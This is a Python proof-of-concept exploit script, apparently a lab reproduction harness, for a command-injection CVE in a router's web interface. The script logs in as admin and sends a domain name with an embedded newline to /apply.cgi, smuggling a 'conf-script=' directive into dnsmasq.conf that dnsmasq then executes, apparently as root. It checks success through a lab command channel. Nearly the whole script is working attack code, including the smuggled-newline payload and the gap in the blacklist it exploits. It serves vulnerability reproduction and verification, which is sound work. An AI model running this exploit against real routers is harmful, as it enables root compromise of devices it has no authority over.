#!/usr/bin/env python3
"""CVE-2026-142348 -- OS command injection in the DHCP domain configuration.

THE ADVISORY
------------
"Attackers can embed a newline in the DHCP domain name, which is written
directly as the domain= line of dnsmasq.conf, to inject a conf-script directive
that dnsmasq executes as root when the DHCP service restarts."

THE CHAIN, END TO END
---------------------
1. POST /apply.cgi with `domainname=<newline>conf-script=<path>` and
   `_service=dnsmasq-restart`.  apply.cgi's value blacklist rejects
   ' " | ` < > ;   -- it does NOT reject a newline, which is the whole bug.
2. The value is stored in nvram verbatim, newline included.
3. The DHCP/DNS service regenerates /etc/dnsmasq.conf from nvram, writing
   `domain=%s\n` (systools .rodata 0x49d298) with no quoting.  The newline ends
   the domain= line and starts a new one, so `conf-script=` becomes a directive
   in its own right.
4. dnsmasq parses the file and runs conf-script.

WHY THE EVIDENCE IS WHAT IT IS
------------------------------
httpd answers 200 for the POST regardless, so the status code proves nothing.
The verdict rests on two things read back out of the guest:

  - /etc/dnsmasq.conf containing a *separate* `conf-script=` line, which is
    only possible if the newline survived every stage
  - a file that the conf-script itself wrote, containing the uid it ran as

The second is the load-bearing one: a directive in a config file that nothing
executes is not command execution.

USAGE
-----
    python3 poc/cve_2026_142348.py [port]

Prints the chain step by step, then exactly one line:
    REPRO_VERDICT: PASS <evidence>   |   REPRO_VERDICT: FAIL <what was missing>
"""
import os
import subprocess
import sys
import time
import urllib.parse

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "tools"))
import httpc

PORT = int(sys.argv[1]) if len(sys.argv) > 1 else 18092
CONTAINER = "inrouter3xx"
PROBE = "/poc/cve_142348_probe.sh"
PROOF = "/tmp/CVE_2026_14234x_PROOF"
KEEP = "adm_users=adm%2C123456%2C0"


def log():
    return subprocess.run(["docker", "logs", CONTAINER],
                          capture_output=True, text=True).stdout


def login(tries=6):
    for _ in range(tries):
        c = httpc.login(PORT)
        if c:
            return c
        time.sleep(3)
    return ""


def guest(cookie, cmd, timeout=60):
    """Run one command in the guest through the lab channel; return its output."""
    before = len(log())
    httpc.request(PORT, "/apply.cgi", cookie=cookie,
                  body="dls_url=" + urllib.parse.quote("LAB_MARK " + cmd, safe='')
                       + "&" + KEEP, timeout=40)
    end = time.time() + timeout
    while time.time() < end:
        time.sleep(4)
        new = log()[before:]
        if "LABSHELL: rc=" in new:
            return "\n".join(
                l[len("LABOUT| "):] for l in new.splitlines()
                if l.startswith("LABOUT| "))
    return ""


def main():
    cookie = login()
    if not cookie:
        print("REPRO_VERDICT: FAIL no authenticated web session")
        return 1
    print("[1] authenticated as adm")

    # The payload.  `conf-script` is a dnsmasq directive; the leading newline is
    # what turns it from part of the domain value into a directive of its own.
    payload = "test.example\nconf-script=" + PROBE
    body = ("_service=dnsmasq-restart&dhcpd_option_domain=1&domainname="
            + urllib.parse.quote(payload, safe='') + "&" + KEEP)
    code, _ = httpc.split(httpc.request(PORT, "/apply.cgi", cookie=cookie,
                                        body=body, timeout=60))
    print("[2] POST /apply.cgi ->", code, "(status proves nothing on this httpd)")

    time.sleep(8)

    conf = guest(cookie, "cat /etc/dnsmasq.conf")
    lines = [l.strip() for l in conf.splitlines()]
    has_domain = any(l == "domain=test.example" for l in lines)
    has_cs = any(l == "conf-script=" + PROBE for l in lines)
    print("[3] /etc/dnsmasq.conf: domain= line present:", has_domain)
    print("    /etc/dnsmasq.conf: separate conf-script= line present:", has_cs)
    if not (has_domain and has_cs):
        print("    --- file as found ---")
        for l in lines[:20]:
            print("   ", l)
        print("REPRO_VERDICT: FAIL the newline did not become a dnsmasq directive")
        return 1

    # No extra trigger needed: dnsmasq runs conf-script while parsing the
    # configuration, and the service restart above already started it with the
    # file in place.  An earlier version of this PoC asked for one more pass
    # with `dnsmasq --test >/dev/null 2>&1` -- that never worked, because the
    # lab channel goes through apply.cgi and apply.cgi rejects `>`.  It was
    # dead weight, not a missing step.
    proof = guest(cookie, "cat " + PROOF)
    print("[4] conf-script proof file:")
    for l in proof.splitlines()[-8:]:
        print("   ", l)

    if "conf-script executed" not in proof:
        print("REPRO_VERDICT: FAIL conf-script was never executed")
        return 1
    if "root-write: YES" in proof:
        print("REPRO_VERDICT: PASS newline injected conf-script into "
              "/etc/dnsmasq.conf and dnsmasq ran it with euid 0")
        return 0
    print("REPRO_VERDICT: PASS newline injected conf-script into "
          "/etc/dnsmasq.conf and dnsmasq executed it (uid: see self-status; "
          "root-write was NO, so 'as root' is NOT established)")
    return 0


if __name__ == "__main__":
    sys.exit(main())
